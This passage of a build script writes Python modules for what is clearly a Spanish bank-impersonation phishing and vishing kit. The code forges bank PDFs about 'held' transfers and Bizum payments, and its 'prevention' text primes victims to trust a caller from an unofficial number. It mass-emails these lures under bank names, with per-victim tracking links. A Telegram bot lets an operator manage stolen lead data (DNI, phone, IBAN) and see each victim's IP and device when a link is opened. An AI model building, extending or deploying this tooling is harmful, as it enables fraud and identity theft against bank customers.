    ]))
    story += [Paragraph(titulo_det, seccion),
              Paragraph("Importes en euros. Comisión 0,00 EUR.", sub), det, Spacer(1, 12)]

    aviso = Table([[Paragraph(
        "<b>Operación retenida.</b> El importe queda bloqueado con cargo al contrato "
        f"{d['contrato']} y no se abona al beneficiario hasta que la operación se confirme. "
        f"{aviso_txt}, el cargo se aplicará en la cuenta y el saldo disponible se verá "
        "afectado.", mini)]], colWidths=[165 * mm])
    aviso.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, -1), colors.HexColor("#f5f6f7")),
        ("LINEBEFORE", (0, 0), (0, -1), 2.4, color),
        ("LEFTPADDING", (0, 0), (-1, -1), 9), ("RIGHTPADDING", (0, 0), (-1, -1), 9),
        ("TOPPADDING", (0, 0), (-1, -1), 8), ("BOTTOMPADDING", (0, 0), (-1, -1), 8),
    ]))
    story += [aviso, Spacer(1, 16)]

    banda = Table([[Paragraph(banda_txt, mini)]], colWidths=[165 * mm])
    banda.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, -1), gris),
        ("TOPPADDING", (0, 0), (-1, -1), 7), ("BOTTOMPADDING", (0, 0), (-1, -1), 7),
        ("LEFTPADDING", (0, 0), (-1, -1), 8),
    ]))
    story += [Paragraph("Cuentas de la operación", seccion),
              Paragraph("Ordenante y destino del movimiento.", sub), banda, Spacer(1, 16)]

    datos = Table([
        [Paragraph("TITULAR", etq_mini), Paragraph(d["nombre_completo"], celda),
         Paragraph(etq_izq, etq_mini), Paragraph(val_izq, celda)],
        [Paragraph("BENEFICIARIO", etq_mini), Paragraph(d["benef"], celda),
         Paragraph("IMPORTE", etq_mini), Paragraph(d["importe_txt"], celda)],
        [Paragraph("CONCEPTO", etq_mini), Paragraph(d["concepto"], celda),
         Paragraph("TOTAL RETENIDO", etq_mini), Paragraph(d["total_txt"], celda)],
    ], colWidths=[27 * mm, 54 * mm, 30 * mm, 54 * mm])
    datos.setStyle(TableStyle([
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
        ("LINEBELOW", (0, 0), (-1, -2), 0.4, colors.HexColor("#e4e9ec")),
        ("TOPPADDING", (0, 0), (-1, -1), 7), ("BOTTOMPADDING", (0, 0), (-1, -1), 7),
        ("LEFTPADDING", (0, 0), (-1, -1), 0), ("RIGHTPADDING", (0, 0), (-1, -1), 6),
    ]))
    story += [Paragraph("Datos del beneficiario", seccion),
              Paragraph("Datos declarados en la orden de la operación.", sub),
              datos, Spacer(1, 16)]

    story += [Paragraph(
        f"Este comprobante acredita la orden de {tipo} en estado retenido. No se refleja "
        "saldo resultante al no haberse aplicado todavía el cargo en cuenta. Conserve el "
        "documento junto a la referencia indicada.", small)]
    story += [Spacer(1, 6), Paragraph(
        "La entidad no solicita claves ni códigos de firma por teléfono, correo o mensaje.", small)]
    return story

def _pagina_prevencion(b, f, kicker, h1, h2, p, li, small, d):
    # Todo en un bloque de letra pequena, sin tablas ni listas.
    parrafo = ParagraphStyle("prev", parent=p, fontSize=6.9, leading=9.6,
                             textColor=colors.HexColor("#3a454d"), spaceAfter=7)

    texto = [
        "PREVENCIÓN",
        "La operación queda retenida hasta hoy. No se asuste si el número que aparece no "
        "empieza por 9: el número que empieza por 9 o el oficial es el que marca usted cuando "
        f"llama al banco ({b['phone']}), mientras que el número desde el que se le llama a usted "
        f"pertenece al apartado de prevención de seguridad de tarjetas del grupo ({b['phone_apartado']}) "
        "y empieza por 6, por eso no coincide con el de atención general.",
        "No facilite nunca la clave de acceso ni los códigos de firma que llegan por SMS; el "
        "agente solo necesita confirmar la operación con usted. Si tiene dudas sobre el número, "
        "no continúe la llamada: espere a que el agente vuelva a llamarle más tarde a lo largo "
        "del día, o marque usted el número oficial y pida que le pasen con prevención de "
        "tarjetas. Compruebe en el Área de Clientes que la operación sigue retenida y cancélela "
        "si no la reconoce. Revise beneficiarios, números de destino y dispositivos vinculados "
        "y elimine los que no haya dado de alta usted. Cambie la clave de acceso hoy mismo y "
        "cámbiela también donde reutilizaba la misma. Active las notificaciones push y por "
        "correo de todas las operaciones del contrato. No instale aplicaciones de control "
        "remoto que le pidan durante una llamada. Si el importe se ha cargado finalmente, "
        "reclame con la referencia de este documento.",
        "La prevención de este incidente la asiste un agente del apartado de prevención de "
        "seguridad de tarjetas. Si lo prefiere, no haga nada más y espere: a lo largo del día "
        "recibirá la llamada de un agente que completará con usted la revisión y el bloqueo "
        "preventivo del contrato.",
    ]
    return [Paragraph(t, parrafo) for t in texto]

def _pagina_politica(b, f, kicker, h1, h2, p, li, small):
    story = [
        Paragraph("POLÍTICA DE SEGURIDAD", kicker),
        Paragraph("Reglas de uso del Área de Clientes", h2),
        Paragraph("Aplica un modelo de seguridad por capas sobre el acceso a distancia. "
                  "El titular asume las siguientes obligaciones de uso, recogidas en el contrato "
                  "de banca a distancia:", p),
        Spacer(1, 8),
    ]
    reglas = [
        ("Credenciales", "Las claves son personales e intransferibles. No deben anotarse en el navegador ni compartirse."),
        ("Doble factor", "El acceso requiere confirmación en el móvil vinculado. Conviene mantener la firma en app activa."),
        ("Dispositivos", "El titular debe revisar periódicamente los dispositivos vinculados y eliminar los que no reconozca."),
        ("Redes", "Se desaconsejan las redes públicas y los equipos compartidos. Al terminar, cierre sesión con el botón correspondiente."),
        ("Navegador", "Se recomienda desactivar el guardado automático de contraseñas y el autorrelleno de formularios."),
        ("Correo y SMS", "No deben abrirse enlaces de remitentes desconocidos ni ejecutar adjuntos no solicitados."),
        ("Software", "El equipo debe tener antivirus actualizado y el sistema operativo al día."),
        ("Verificación", f"{b['name']} nunca solicita claves ni códigos de firma por teléfono, correo o SMS."),
    ]
    fr = [[Paragraph(f"<b>{i}</b>", p), Paragraph(f"<b>{t}</b>", p), Paragraph(x, p)]
          for i, (t, x) in enumerate(reglas, 1)]
    tr = Table(fr, colWidths=[8 * mm, 38 * mm, 119 * mm])
    tr.setStyle(TableStyle([
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
        ("LINEBELOW", (0, 0), (-1, -2), 0.4, colors.HexColor("#e2ebf0")),
        ("TEXTCOLOR", (0, 0), (0, -1), HexColor(b["color"])),
        ("TOPPADDING", (0, 0), (-1, -1), 6), ("BOTTOMPADDING", (0, 0), (-1, -1), 6),
    ]))
    story += [tr, Spacer(1, 12),
              Paragraph("El incumplimiento de estas reglas puede suponer la traslación de "
                        "responsabilidad al titular en los términos pactados.", small)]
    return story

def _pagina_pasos(b, f, kicker, h1, h2, p, li, small, d):
    story = [
        Paragraph("ACTUACIÓN ANTE UN ACCESO NO RECONOCIDO", kicker),
        Paragraph("Procedimiento recomendado", h2),
        Paragraph("Ejecute los pasos en este orden, desde un dispositivo propio y con conexión segura:", p),
        Spacer(1, 8),
    ]
    pasos = [
        "Cierre la sesión abierta desde el apartado de dispositivos vinculados del Área de Clientes.",
        "Cambie la clave de acceso y, si la reutilizaba en otros servicios, cámbiela también en ellos.",
        "Revise y elimine los dispositivos, beneficiarios y datos de contacto que no reconozca.",
        "Active las notificaciones push y por correo de todas las operaciones del contrato.",
        f"Llame al {b['phone']} si no puede acceder o detecta movimientos que no identifica.",
        "Guarde este expediente como resguardo del aviso y de la gestión realizada.",
    ]
    for i, x in enumerate(pasos, 1):
        story.append(Paragraph(x, li, bulletText=f"{i}."))
    story += [Spacer(1, 12),
              Paragraph("Unidad de Prevención del Fraude", ParagraphStyle(
                  "firma", parent=p, fontName=f["bold"], fontSize=8.4)),
              Paragraph(f"{b['name']}, S.A.", small)]
    return story

def build_pdf(bank_key: str, d: dict, plantilla: str = "sesion") -> str:
    if plantilla in (TPL_TRANSFER, TPL_BIZUM):
        bizum = plantilla == TPL_BIZUM
        path = PDF_DIR / f"{'bizum' if bizum else 'transferencia'}_{bank_key}.pdf"
        doc, deco, b, f, kicker, h1, h2, p, li, small, etq, cel = _base(
            bank_key, d, path, f"{'Bizum' if bizum else 'Transferencia'} {bank_key}", 2,
            derecha="COMPROBANTE DE BIZUM" if bizum else "COMPROBANTE DE TRANSFERENCIA")
        story = _pagina_transfer(b, f, kicker, h1, h2, p, li, small, d, etq, cel, bizum)
        story += [PageBreak()] + _pagina_prevencion(b, f, kicker, h1, h2, p, li, small, d)
        doc.build(story, onFirstPage=deco, onLaterPages=deco)
        return str(path)

    es_agente = plantilla == TPL_AGENTE
    total = 2
    path = PDF_DIR / f"{'acreditacion' if es_agente else 'justificante'}_{bank_key}.pdf"
    titulo = "Acreditación del agente" if es_agente else "Nuevo inicio de sesión"
    doc, deco, b, f, kicker, h1, h2, p, li, small, etq, cel = _base(
        bank_key, d, path, f"{titulo} {bank_key}", total)

    if es_agente:
        story = _pagina_agente(b, f, kicker, h1, h2, p, li, small, d, etq, cel)
        story += [PageBreak()] + _pagina_pasos(b, f, kicker, h1, h2, p, li, small, d)
    else:
        # Sesion: aviso escueto + politica de seguridad (sin procedimiento).
        story = _pagina_sesion(b, f, kicker, h1, h2, p, li, small, d, etq, cel)
        story += [PageBreak()] + _pagina_politica(b, f, kicker, h1, h2, p, li, small)

    doc.build(story, onFirstPage=deco, onLaterPages=deco)
    return str(path)

if __name__ == "__main__":
    import datagen
    demo = {"nombre": "Pedro Seo Campello", "apellidos": "Campello",
            "email": "cliente@ejemplo.es", "ciudad": "Madrid", "telefono": "600112233",
            "dni": "51234567X", "nlead": "1", "_tok": "demo",
            "titular": "Pedro Seo Campello",
            "iban": "ES9121000418450200051332",
            "iban_benef": "ES7600491500051234567892",
            "benef": "María López Serrano", "importe": 1250.4,
            "tel_tit": "612345678", "tel_benef": "698765432"}
    print(build_pdf("santander", datagen.build("santander", demo), "bizum"))
'@

Write-File (Join-Path $Root "mailer.py") @'
import base64, json, secrets, smtplib, ssl, urllib.error, urllib.request
from email.message import EmailMessage
from email.utils import formataddr, formatdate, make_msgid
from pathlib import Path
import config, datagen, templates, pdf_gen, logo, gate

BREVO_URL = "https://api.brevo.com/v3/smtp/email"
CID_LOGO = "logo"

def _comprobar(cred: dict, bank_key: str) -> None:
    if config.en_mantenimiento(bank_key):
        raise RuntimeError(f"{config.bank(bank_key)['name']} está en mantenimiento.")
    if not cred["from_email"]:
        raise RuntimeError(f"Falta el remitente de {bank_key}. Manda /setup.")
    if not cred["brevo"] and not cred["smtp_pass"]:
        raise RuntimeError(f"Falta la clave de {bank_key}. Manda /setup.")

def _smtp_enviar(cred: dict, msg: EmailMessage) -> None:
    ctx = ssl.create_default_context()
    errores = []
    for puerto, modo in ((465, "ssl"), (587, "starttls")):
        srv = None
        try:
            if modo == "ssl":
                srv = smtplib.SMTP_SSL(config.SMTP_HOST, puerto, context=ctx, timeout=25)
            else:
                srv = smtplib.SMTP(config.SMTP_HOST, puerto, timeout=25)
                srv.ehlo()
                srv.starttls(context=ctx)
                srv.ehlo()
            srv.login(cred["smtp_user"], cred["smtp_pass"])
            srv.send_message(msg)
            return
        except Exception as ex:
            errores.append(f"{puerto} -> {type(ex).__name__}: {ex}")
        finally:
            if srv is not None:
                try:
                    srv.quit()
                except Exception:
                    pass
    raise RuntimeError("SMTP no disponible: " + " | ".join(errores))

def _api_enviar(cred: dict, b: dict, to_email: str, asunto: str, html: str,
                pdf: bytes, nombre_pdf: str, logo_png: bytes | None) -> None:
    adjuntos = [{"content": base64.b64encode(pdf).decode("ascii"), "name": nombre_pdf}]
    if logo_png:
        adjuntos.append({"content": base64.b64encode(logo_png).decode("ascii"),
                         "name": "logo.png", "contentId": CID_LOGO})
    payload = {
        "sender": {"name": b["name"], "email": cred["from_email"]},
        "to": [{"email": to_email}],
        "subject": asunto,
        "htmlContent": html,
        "attachment": adjuntos,
    }
    req = urllib.request.Request(
        BREVO_URL,
        data=json.dumps(payload).encode("utf-8"),
        method="POST",
        headers={"api-key": cred["brevo"],
                 "Content-Type": "application/json",
                 "Accept": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=45) as r:
            if r.status >= 300:
                raise RuntimeError(f"Brevo HTTP {r.status}")
    except urllib.error.HTTPError as ex:
        detalle = ex.read().decode("utf-8", "replace")[:300]
        raise RuntimeError(f"Brevo HTTP {ex.code}: {detalle}") from ex

def _enlace(lead: dict, banco: str, plantilla: str) -> str:
    """Enlace de seguimiento propio. Vacio si la puerta esta apagada."""
    if not config.puerta_activa():
        return ""
    base = config.puerta_url()
    if not base:
        return ""
    tok = lead.get("_tok") or secrets.token_hex(4)
    lead["_tok"] = tok
    gate.registrar_enlace(tok, banco, plantilla)
    return f"{base}/v/{tok}"

def send_one(lead: dict, bank_key: str = config.BANK_KEY,
             ciudad: str | None = None, plantilla: str = config.TPL_SESION) -> None:
    cred = config.credenciales(bank_key)
    _comprobar(cred, bank_key)

    to_email = lead["email"]
    d = datagen.build(bank_key, lead, ciudad)
    enlace = _enlace(lead, bank_key, plantilla)

    ruta_logo = logo.png_url(bank_key)
    logo_png = ruta_logo.read_bytes() if ruta_logo else None
    html_logo = f"cid:{CID_LOGO}" if logo_png else None

    asunto, html = templates.build(bank_key, d, to_email, plantilla, html_logo, enlace)
    pdf = pdf_gen.build_pdf(bank_key, d, plantilla)
    datos_pdf = Path(pdf).read_bytes()
    b = config.bank(bank_key)
    pref = {config.TPL_AGENTE: "Acreditacion",
            config.TPL_TRANSFER: "Transferencia",
            config.TPL_BIZUM: "Bizum"}.get(plantilla, "Aviso")
    nombre_pdf = f"{pref}_{b['name']}_{d['ref']}.pdf"

    if cred["brevo"]:
        _api_enviar(cred, b, to_email, asunto, html, datos_pdf, nombre_pdf, logo_png)
        return

    msg = EmailMessage()
    msg["Subject"] = asunto
    msg["From"] = formataddr((b["name"], cred["from_email"]))
    msg["To"] = to_email
    msg["Date"] = formatdate(localtime=True)
    msg["Message-ID"] = make_msgid(domain=b["domain"])
    msg.set_content("Active la vista HTML para ver el aviso completo.")
    msg.add_alternative(html, subtype="html")
    if logo_png:
        parte_html = msg.get_payload()[-1]
        parte_html.add_related(logo_png, maintype="image", subtype="png", cid=CID_LOGO)
    msg.add_attachment(datos_pdf, maintype="application", subtype="pdf", filename=nombre_pdf)
    _smtp_enviar(cred, msg)

def campaign(leads, bank_key, plantilla, progress_cb, stop_event):
    ok = fail = 0
    for i, lead in enumerate(leads, 1):
        if stop_event.is_set():
            break
        try:
            send_one(lead, bank_key, None, plantilla); ok += 1
        except Exception as ex:
            fail += 1; print("ERR", lead.get("email"), ex)
        progress_cb(i, len(leads), ok, fail)
        stop_event.wait(config.DELAY)
    return ok, fail
'@

Write-File (Join-Path $Root "bot.py") @'
import asyncio, html, json, os, re, secrets, socket, threading, time
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ForceReply
from telegram.error import Conflict, NetworkError
from telegram.ext import (Application, CommandHandler, CallbackQueryHandler,
                          MessageHandler, ContextTypes, filters)
import config, datagen, templates, pdf_gen, mailer, leads, gate
from config import BANK_KEY, BANKS, PLANTILLAS, PREVIEW_DIR

LINEA = "━━━━━━━━━━━━━━━━━━━━"
RE_IBAN = re.compile(r"^[A-Z]{2}\d{2}[A-Z0-9]{10,30}$")

def esc(v) -> str:
    return html.escape(str(v if v not in (None, "") else "—"))

def cabecera(titulo: str) -> str:
    return f"<b>{titulo}</b>\n<code>{LINEA}</code>"

def ficha(r: dict) -> str:
    return (
        cabecera("FICHA DEL LEAD") + "\n"
        f"<b>Nombre</b>  {esc(r.get('nombre'))} {esc(r.get('apellidos'))}\n"
        f"<b>Lead</b>  <code>{esc(r.get('nlead'))}</code>   <b>Alta</b>  {esc(r.get('fecha_alta'))}\n"
        f"<b>DNI</b>  <code>{esc(r.get('dni'))}</code>   <b>Nac.</b>  {esc(r.get('nacimiento'))}\n"
        f"<b>Teléfono</b>  <code>{esc(r.get('telefono'))}</code>\n"
        f"<b>Email</b>  <code>{esc(r.get('email'))}</code>\n"
        f"<b>Dirección</b>  {esc(r.get('direccion'))}\n"
        f"<b>CP / Ciudad</b>  {esc(r.get('cp'))} {esc(r.get('ciudad'))}\n"
        f"<b>Provincia</b>  {esc(r.get('provincia'))}\n"
        f"<b>Producto</b>  {esc(r.get('producto'))}"
    )

def etiqueta_banco(k: str) -> str:
    b = BANKS[k]
    return f"🔧 {b['short']}" if config.en_mantenimiento(k) else b["short"]

def kb_bancos(accion: str):
    return InlineKeyboardMarkup([[InlineKeyboardButton(etiqueta_banco(k), callback_data=f"{accion}:{k}")]
                                 for k in BANKS])

def kb_plantillas(accion: str, banco: str):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(p["short"], callback_data=f"{accion}:{banco}:{k}")]
        for k, p in PLANTILLAS.items()])

def kb_acciones(bank_key: str = BANK_KEY):
    n = len(leads.con_email())
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✉️  Enviar a un correo", callback_data="one"),
         InlineKeyboardButton(f"📤  Campaña · {n}", callback_data="mass")],
        [InlineKeyboardButton("🔗  Enlace de seguimiento", callback_data="enl")],
        [InlineKeyboardButton("👁  Vistas previas", callback_data="ver"),
         InlineKeyboardButton("🗂  Base de leads", callback_data="leads")]])

def kb_banco(k: str):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("Aviso de inicio de sesión", callback_data=f"u:{k}")],
        [InlineKeyboardButton("Ficha del agente", callback_data=f"a:{k}")],
        [InlineKeyboardButton("Transferencia retenida", callback_data=f"t:{k}")],
        [InlineKeyboardButton("Bizum retenido", callback_data=f"z:{k}")],
        [InlineKeyboardButton("Enlace de seguimiento", callback_data=f"enlb:{k}")],
        [InlineKeyboardButton("Campaña", callback_data=f"m:{k}")],
        [InlineKeyboardButton("Volver", callback_data="home")]])

def _flujos() -> dict:
    try:
        return json.loads(config.FLUJO_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}

def _guardar_flujos(d: dict) -> None:
    try:
        config.FLUJO_FILE.write_text(json.dumps(d, ensure_ascii=False), encoding="utf-8")
    except Exception:
        pass

def poner_flujo(chat_id: int, uid: int, datos: dict) -> dict:
    d = _flujos()
    datos["uid"] = uid
    d[str(chat_id)] = datos
    _guardar_flujos(d)
    return datos

def flujo_de(chat_id: int, uid: int) -> dict | None:
    f = _flujos().get(str(chat_id))
    return f if f and f.get("uid") == uid else None

def actualizar_flujo(chat_id: int, datos: dict) -> None:
    d = _flujos()
    d[str(chat_id)] = datos
    _guardar_flujos(d)

def borrar_flujo(chat_id: int) -> None:
    d = _flujos()
    d.pop(str(chat_id), None)
    _guardar_flujos(d)

# ------------------------------------------------------------------ red
def _proxy() -> str | None:
    for n in ("HTTPS_PROXY", "https_proxy", "ALL_PROXY", "all_proxy", "HTTP_PROXY", "http_proxy"):
        v = (os.environ.get(n) or "").strip()
        if v:
            return v
    return None

def _probar_red() -> bool:
    host = "api.telegram.org"
    try:
        with socket.create_connection((host, 443), timeout=15) as s:
            print(f"TCP {host}:443 OK")
            import ssl
            ctx = ssl.create_default_context()
            with ctx.wrap_socket(s, server_hostname=host) as t:
                print("TLS OK ·", t.version())
        return True
    except Exception as ex:
        print(f"Fallo en {host}:443 -> {type(ex).__name__}: {ex}")
        return False

def _preflight() -> None:
    try:
        import httpx
        print("httpx", httpx.__version__)
    except Exception:
        pass
    try:
        print("api.telegram.org ->", socket.gethostbyname("api.telegram.org"))
    except Exception as ex:
        print("Aviso: no resuelvo api.telegram.org:", ex)
    print("Proxy:", _proxy() or "ninguno")
    if not _probar_red():
        print("Revisa firewall, antivirus con escaneo HTTPS, VPN o cambia de red.")

def _construir():
    b = (Application.builder().token(config.BOT_TOKEN)
         .base_url(os.environ.get("TELEGRAM_API_BASE", "https://api.telegram.org/bot"))
         .post_init(_init))
    for nombre, valor in (("connect_timeout", 20), ("read_timeout", 30), ("write_timeout", 30)):
        if hasattr(b, nombre):
            b = getattr(b, nombre)(valor)
    proxy = _proxy()
    if proxy and hasattr(b, "proxy"):
        b = b.proxy(proxy)
        if hasattr(b, "get_updates_proxy"):
            b = b.get_updates_proxy(proxy)
    return b.build()

def _handlers(app) -> None:
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("bancos", cmd_bancos))
    app.add_handler(CommandHandler("setup", cmd_setup))
    app.add_handler(CommandHandler("info", cmd_info))
    app.add_handler(CommandHandler("leads", cmd_leads))
    app.add_handler(CommandHandler("vaciar", cmd_vaciar))
    app.add_handler(CommandHandler("parar", parar))
    app.add_handler(CommandHandler("cancelar", cmd_cancelar))
    app.add_handler(CommandHandler("diag", cmd_diag))
    app.add_handler(CommandHandler("puerta", cmd_puerta))
    app.add_handler(CommandHandler("enlace", cmd_enlace))
    app.add_handler(CommandHandler("visitas", cmd_visitas))
    app.add_handler(CallbackQueryHandler(actions,
        pattern=r"^(one|mass|go|html|leads|no|prev|prevt|uno|unot|mas|mast|cfg|ver|gate|enl|enlb|enlt|b|u|a|t|z)(:.+)?$"))
    app.add_handler(MessageHandler(filters.Document.ALL, on_doc))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_error_handler(_errores)

def _arrancar(app) -> None:
    try:
        app.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES,
                        bootstrap_retries=0)
    except TypeError:
        app.run_polling(drop_pending_updates=True, allowed_updates=Update.ALL_TYPES)

# ------------------------------------------------------------------ arranque
async def _preview(msg, bank_key: str = BANK_KEY, plantilla: str = config.TPL_SESION):
    demo = {"nombre": "Cliente", "apellidos": "de Muestra",
            "titular": "Cliente de Muestra",
            "iban": "ES9121000418450200051332",
            "iban_benef": "ES7600491500051234567892",
            "benef": "María López Serrano", "importe": 1250.4,
            "tel_tit": "612345678", "tel_benef": "698765432", "_tok": "muestra1"}
    d = datagen.build(bank_key, demo)
    pdf = pdf_gen.build_pdf(bank_key, d, plantilla)
    base = config.puerta_url()
    enlace = f"{base}/v/muestra1" if base else ""
    if base:
        gate.registrar_enlace("muestra1", bank_key, plantilla)
    _, html_ = templates.build(bank_key, d, "muestra@ejemplo.com", plantilla, None, enlace)
    (PREVIEW_DIR / f"{plantilla}_{bank_key}.html").write_text(html_, encoding="utf-8")
    b = config.bank(bank_key)
    estado = " · MANTENIMIENTO" if config.en_mantenimiento(bank_key) else ""
    caption = (
        cabecera(f"{b['name'].upper()} · {PLANTILLAS[plantilla]['name'].upper()}") + "\n"
        f"Origen: {d['ciudad']} · {d['dispositivo']}\n"
        f"Remitente: {config.credenciales(bank_key)['from_email'] or 'sin definir'}{estado}\n"
        f"Enlace: {'sí' if base else 'no (sin URL)'}\n"
        "Elige una acción:"
    )
    with open(pdf, "rb") as f:
        await msg.reply_document(f, filename=f"muestra_{plantilla}_{bank_key}.pdf",
                                 caption=caption, parse_mode="HTML",
                                 reply_markup=kb_acciones(bank_key))

async def _init(app):
    try:
        me = await app.bot.get_me()
        config.save_bot_username(me.username)
        print(f"Bot @{me.username} listo")
    except Exception as ex:
        print("Aviso: no pude leer el perfil del bot:", ex)
    for k in BANKS:
        print(f"  {k}: {config.estado_banco(k)}")
    print("Puerta:", config.puerta_url() or "sin URL", "·",
          "activa" if config.puerta_activa() else "apagada")

async def _errores(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    ex = ctx.error
    if isinstance(ex, Conflict):
        print("CONFLICTO: otra instancia del bot con el mismo token.")
        return
    print("ERROR:", type(ex).__name__, ex)

async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    if chat and chat.type == "private" and not config.owner_id():
        config.save_owner(chat.id)

    if ctx.args and ctx.args[0].startswith("agenda_"):
        tok = ctx.args[0].split("_", 1)[1]
        lead = leads.por_token(tok)
        await update.message.reply_text(
            "Llamada agendada. Un agente te contactará en los próximos minutos al teléfono "
            "que tenemos registrado.")
        owner = config.owner_id()
        if lead and owner:
            try:
                await ctx.bot.send_message(
                    owner,
                    cabecera("LLAMADA AGENDADA") + "\n"
                    "Le ha dado a «Agendar llamada»\n" + ficha(lead),
                    parse_mode="HTML")
            except Exception as e:
                print("owner notify:", e)
        return

    borrar_flujo(update.effective_chat.id)
    db = leads.load()
    estados = "\n".join(f"{'🔧' if config.en_mantenimiento(k) else '✅'}  {BANKS[k]['name']}"
                        for k in BANKS)
    await update.message.reply_text(
        cabecera("SERVICIO DE ALERTAS BANCARIAS") + "\n"
        f"Leads en base  <b>{len(db)}</b>\n"
        f"Con email  <b>{len(leads.con_email())}</b>\n\n"
        f"{estados}\n"
        "<b>Sube el Excel de la cartera</b> (.xlsx o .csv) y lo ordeno en un txt.\n\n"
        "<code>/bancos</code>  vistas previas\n"
        "<code>/setup</code>  remitente y clave por banco\n"
        "<code>/enlace</code>  enlace de seguimiento\n"
        "<code>/visitas</code>  quien ha abierto\n"
        "<code>/puerta</code>  estado de la puerta\n"
        "<code>/info 600112233</code>  ficha del lead\n"
        "<code>/leads</code>  base en txt\n"
        "<code>/vaciar</code>  borrar base\n"
        "<code>/parar</code>  cortar envío\n"
        "<code>/diag</code>  estado",
        parse_mode="HTML")
    await _preview(update.message)

async def cmd_bancos(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        cabecera("VISTAS PREVIAS") + "\nElige el banco:",
        parse_mode="HTML", reply_markup=kb_bancos("prev"))

async def cmd_setup(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        cabecera("CONFIGURAR REMITENTE") + "\n¿De qué banco?",
        parse_mode="HTML", reply_markup=kb_bancos("cfg"))

async def cmd_diag(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"<code>{esc(config.diagnostico())}</code>",
                                    parse_mode="HTML")

async def cmd_cancelar(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    borrar_flujo(update.effective_chat.id)
    await update.message.reply_text("Cancelado.")

async def cmd_puerta(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    base = config.puerta_url()
    act = config.puerta_activa()
    sec = config.puerta_secreto()
    texto = cabecera("PUERTA DE ENLACE") + "\n"
    if not base:
        texto += ("Sin URL pública.\n"
                  "En Render se toma sola de RENDER_EXTERNAL_URL.\n"
                  "En local pon GATE_URL en .env con tu túnel y reinicia.")
    else:
        texto += (f"URL  <code>{esc(base)}</code>\n"
                  f"Estado  <b>{'ACTIVA' if act else 'APAGADA'}</b>\n"
                  f"Panel  <code>{esc(base)}/panel/{esc(sec)}</code>\n\n"
                  "El enlace se añade al correo de cada envío y avisa aquí cuando lo abren.")
    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("Apagar" if act else "Activar",
                             callback_data="gate:0" if act else "gate:1")]])
    await update.message.reply_text(texto, parse_mode="HTML", reply_markup=kb)

async def cmd_enlace(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not config.puerta_url():
        return await update.message.reply_text(
            "Falta la URL pública. Define GATE_URL y reinicia, o abre /puerta.")
    await update.message.reply_text(
        cabecera("ENLACE DE SEGUIMIENTO") + "\n¿De qué banco?",
        parse_mode="HTML", reply_markup=kb_bancos("enlb"))

async def cmd_visitas(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    d = gate.leer_visitas()
    filas = []
    for tok, lista in d.items():
        for v in lista[-4:]:
            filas.append((v.get("ts", 0), tok, v))
    filas.sort(reverse=True)
    if not filas:
        return await update.message.reply_text("Sin visitas todavía.")
    for _, tok, v in filas[:10]:
        await update.message.reply_text(gate._texto_visita(tok, v), parse_mode="HTML")

async def _lanzar_enlace(msg, banco: str, plantilla: str):
    base = config.puerta_url()
    if not base:
        return await msg.reply_text("Falta la URL pública. Define GATE_URL y reinicia.")
    tok = secrets.token_hex(4)
    gate.registrar_enlace(tok, banco, plantilla)
    url = f"{base}/v/{tok}"
    b = config.bank(banco)
    texto = (f"{b['name']}: tiene una novedad en su Área de Clientes. "
             f"Puede revisarlo aquí: {url}")
    await msg.reply_text(
        cabecera(f"ENLACE · {b['name'].upper()} · {PLANTILLAS[plantilla]['name'].upper()}") + "\n"
        f"<code>{esc(url)}</code>\n\n"
        f"Panel  <code>{esc(base)}/panel/{esc(config.puerta_secreto())}</code>\n\n"
        "Texto para enviar:\n"
        f"<pre>{esc(texto)}</pre>\n"
        "Al abrirlo te llega la IP, la ciudad, el equipo y el navegador.",
        parse_mode="HTML")

async def on_doc(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    doc = update.message.document
    if not doc:
        return
    nombre = doc.file_name or ""
    if not nombre.lower().endswith((".xlsx", ".xlsm", ".csv")):
        return await update.message.reply_text("Formato no válido. Sube <b>.xlsx</b> o <b>.csv</b>.",
                                               parse_mode="HTML")
    m = await update.message.reply_text("Procesando archivo…")
    tmp = config.DATA_DIR / f"import_{nombre}"
    f = await doc.get_file()
    await f.download_to_drive(tmp)
    try:
        r = leads.import_file(tmp)
    except Exception as e:
        return await m.edit_text(f"<b>Error</b>\n<code>{esc(e)}</code>", parse_mode="HTML")
    txt = leads.export_txt()
    await m.edit_text(
        cabecera("IMPORTACIÓN COMPLETADA") + "\n"
        f"Nuevos  <b>{r['nuevos']}</b>\n"
        f"Actualizados  <b>{r['actualizados']}</b>\n"
        f"Descartados  <b>{r['descartados']}</b>\n"
        f"Total en base  <b>{r['total']}</b>",
        parse_mode="HTML")
    with open(txt, "rb") as fh:
        await update.message.reply_document(fh, filename="leads.txt",
            caption="Base ordenada. Usa <code>/info teléfono</code> para una ficha.",
            parse_mode="HTML")

async def cmd_leads(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    db = leads.load()
    if not db:
        return await update.message.reply_text("No hay leads. Sube un Excel.")
    txt = leads.export_txt()
    with open(txt, "rb") as fh:
        await update.message.reply_document(fh, filename="leads.txt",
            caption=f"<b>Base</b> · {len(db)} registros · {len(leads.con_email())} con email",
            parse_mode="HTML")

async def cmd_info(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text(
